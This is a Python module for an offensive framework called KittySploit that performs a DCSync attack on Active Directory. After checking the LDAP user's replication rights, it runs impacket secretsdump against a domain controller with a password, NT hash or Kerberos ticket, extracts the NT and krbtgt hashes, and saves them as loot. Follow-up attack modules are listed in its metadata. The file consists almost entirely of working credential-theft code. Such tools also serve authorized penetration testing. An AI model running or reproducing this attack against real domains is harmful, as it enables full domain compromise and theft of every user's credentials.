#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
DCSync via impacket secretsdump when the LDAP session principal has replication rights.

Supports password, NT hash (-hashes), and Kerberos ccache (-k / KRB5CCNAME) like kerberoast.
"""

from __future__ import annotations

import os
import shlex
import shutil
import subprocess

from kittysploit import *
from lib.protocols.ldap.dcsync_rights import LdapDcsyncMixin
from lib.protocols.ldap.ldap_post_client import LdapPostClient


class Module(Post, LdapPostClient, LdapDcsyncMixin):
    __info__ = {
        "name": "LDAP DCSync (secretsdump)",
        "description": (
            "Checks DCSync-related rights for the LDAP bind user, then runs impacket "
            "secretsdump -just-dc against a domain controller when available."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.LDAP,
        "tags": ["ad", "ldap", "dcsync", "impacket", "credentials"],
        "agent": {
            "risk": "critical",
            "effects": ["credential_access"],
            "expected_requests": 2,
            "reversible": False,
            "approval_required": True,
            "produces": ["credentials"],
            "chain": {
                "consumes_capabilities": ["ldap_access"],
                "produces_capabilities": ["nt_hashes", "krbtgt_hash"],
                "suggested_followups": [
                    "post/smb/manage/relay_coercion_router",
                    "post/ldap/gather/kerberoast",
                ],
            },
        },
    }

    dc_host = OptString("", "Domain controller FQDN/IP (default: LDAP session host)", False)
    target_user = OptString("", "User to DCSync (empty = all via -just-dc)", False)
    secretsdump_binary = OptString("secretsdump.py", "secretsdump path or name in PATH", False)
    auth_user = OptString("", "Override bind user", False)
    auth_password = OptString("", "Override password", False)
    auth_nthash = OptString("", "NT hash (32 hex) for -hashes", False)
    krb5_ccache = OptString("", "KRB5CCNAME for -k", False)
    use_kerberos = OptBool(False, "Pass -k to secretsdump", False)
    dry_run = OptBool(False, "Only print command and ACL hints", False)
    save_loot = OptBool(True, "Write NT/hash lines to output/loot/", False)
    force = OptBool(False, "Run secretsdump even if ACL hints are empty", False)
    timeout = OptInteger(300, "secretsdump timeout seconds", False)

    def run(self):
        try:
            conn = self.get_ldap_connection()
            auth = self.session_auth_material()
            user = auth.get("user") or ""
            password = auth.get("password") or ""
            nthash = (auth.get("nthash") or "").strip()
            ccache = (auth.get("ccache") or "").strip()
            domain = auth.get("domain") or self.domain or ""
            if not user:
                print_error("LDAP session has no bind username in session data")
                return False
            if not password and not nthash and not ccache and not self.use_kerberos:
                print_error(
                    "No password, hash, or ccache — set auth_nthash or krb5_ccache "
                    "(or use_kerberos with KRB5CCNAME)"
                )
                return False

            binder_sid = self.binder_object_sid()
            acl_hints = self.dcsync_acl_hints()

            print_info("=" * 80)
            print_status(f"Bind user: {user}")
            if binder_sid:
                print_info(f"  objectSid: {binder_sid}")
            for hint in acl_hints:
                print_warning(f"  ACL: {hint}")
            if not acl_hints and not self.force:
                print_error("No DCSync ACL hints — aborting (use force=true to override)")
                return False

            session = self.framework.session_manager.get_session(
                str(self.session_id.value if hasattr(self.session_id, "value") else self.session_id)
            )
            host = str(self.dc_host or (session.host if session else "") or conn.server.host).strip()
            domain = domain or self.domain or host
            binary = str(self.secretsdump_binary or "secretsdump.py").strip()
            resolved = shutil.which(binary) if os.path.basename(binary) == binary else binary
            if not resolved or not os.path.isfile(resolved):
                if shutil.which("secretsdump.py"):
                    resolved = shutil.which("secretsdump.py")
                elif shutil.which("impacket-secretsdump"):
                    resolved = shutil.which("impacket-secretsdump")
            if not resolved:
                print_error("secretsdump not found — install impacket")
                return False

            if nthash:
                cred = f"{domain}/{user}"
                cmd = [resolved, cred, "-hashes", f":{nthash}", "-just-dc"]
            elif self.use_kerberos or ccache:
                cmd = [resolved, f"{domain}/{user}", "-k", "-no-pass", "-just-dc"]
            else:
                cmd = [resolved, f"{domain}/{user}:{password}", "-just-dc"]
            if self.target_user:
                cmd.extend(["-user", str(self.target_user)])
            cmd.append(host)
            print_status("Command: " + " ".join(shlex.quote(c) for c in cmd))
            if self.dry_run:
                return True

            env = os.environ.copy()
            if ccache:
                env["KRB5CCNAME"] = ccache

            proc = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                timeout=int(self.timeout or 300),
                env=env,
            )
            output = (proc.stdout or "") + "\n" + (proc.stderr or "")
            if proc.returncode != 0:
                print_error(f"secretsdump failed (code {proc.returncode})")
                print_info(output[-2000:])
                return False

            lines = [ln for ln in output.splitlines() if "::" in ln or "$" in ln]
            for ln in lines[:40]:
                print_info(ln[:120])
            if self.save_loot and lines:
                relpath = f"loot/dcsync_{host.replace('.', '_')}.txt"
                if self.write_out_dir(relpath, "\n".join(lines) + "\n", quiet=True):
                    print_success(f"Loot written to {self.output_dir_path(relpath)}")
            print_success(f"DCSync complete — {len(lines)} hash line(s)")
            return self.module_result(success=True, data={"lines": lines[:100]})
        except subprocess.TimeoutExpired:
            print_error("secretsdump timed out")
            return False
        except Exception as exc:
            print_error(f"DCSync failed: {exc}")
            return False